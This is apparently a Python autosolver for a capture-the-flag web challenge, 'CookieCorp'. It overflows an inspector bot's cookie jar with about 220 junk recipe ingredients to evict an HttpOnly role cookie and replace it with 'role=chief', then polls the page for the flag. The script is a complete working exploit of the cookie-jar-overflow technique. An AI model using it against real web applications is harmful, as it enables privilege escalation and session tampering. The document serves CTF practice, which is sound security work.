#!/usr/bin/env python3
"""
CookieCorp autosolver.

Exploit: cookie-jar overflow -> evict the inspector's HttpOnly `role` cookie ->
overwrite it with `role=chief` -> the review console's automatic seal call runs
as the Chief and bakes the flag into our own recipe.

The whole exploit is delivered as a *recipe*: every ingredient becomes a cookie
in the inspector bot's browser. We prepend a big flood of junk ingredients
(evicting the Medium-priority HttpOnly `role` cookie once the ~180/domain jar
overflows; the High-priority `session` cookie survives), then place the payload
ingredient `role=chief` LAST -- so it is written only after the real `role`
cookie has already been evicted (the browser refuses to overwrite a live
HttpOnly cookie of the same name).

Usage: python3 solve.py [BASE_URL]
"""
import sys
import time
import re
import secrets
import requests

BASE = (sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:3000").rstrip("/")
FLOOD = int(sys.argv[2]) if len(sys.argv) > 2 else 220  # junk ingredients before payload


def main():
    s = requests.Session()
    user = "solver_" + secrets.token_hex(4)
    pw = secrets.token_hex(8)

    r = s.post(f"{BASE}/register", json={"username": user, "password": pw})
    r.raise_for_status()
    print(f"[+] registered {user}")

    # Build the payload recipe: flood first, then overwrite role=chief last.
    ingredients = [{"name": f"c{i:03d}", "value": "x"} for i in range(FLOOD)]
    ingredients.append({"name": "role", "value": "chief"})

    r = s.post(f"{BASE}/api/recipe", json={"title": "golden batch", "ingredients": ingredients})
    r.raise_for_status()
    rid = r.json()["id"]
    print(f"[+] created recipe {rid} with {r.json()['ingredients']} ingredients")

    r = s.post(f"{BASE}/api/recipe/{rid}/submit")
    r.raise_for_status()
    print("[+] submitted for review; waiting for the inspector...")

    flag = None
    for _ in range(40):
        time.sleep(1)
        html = s.get(f"{BASE}/recipe/{rid}").text
        m = re.search(r"sun\{[^}]+\}", html)
        if m:
            flag = m.group(0)
            break
        if "STANDARD SEAL" in html:
            print("[-] recipe got only the standard seal -- payload did not take")
            break

    if flag:
        print(f"[+] FLAG: {flag}")
        return 0
    print("[-] no flag recovered")
    return 1


if __name__ == "__main__":
    sys.exit(main())
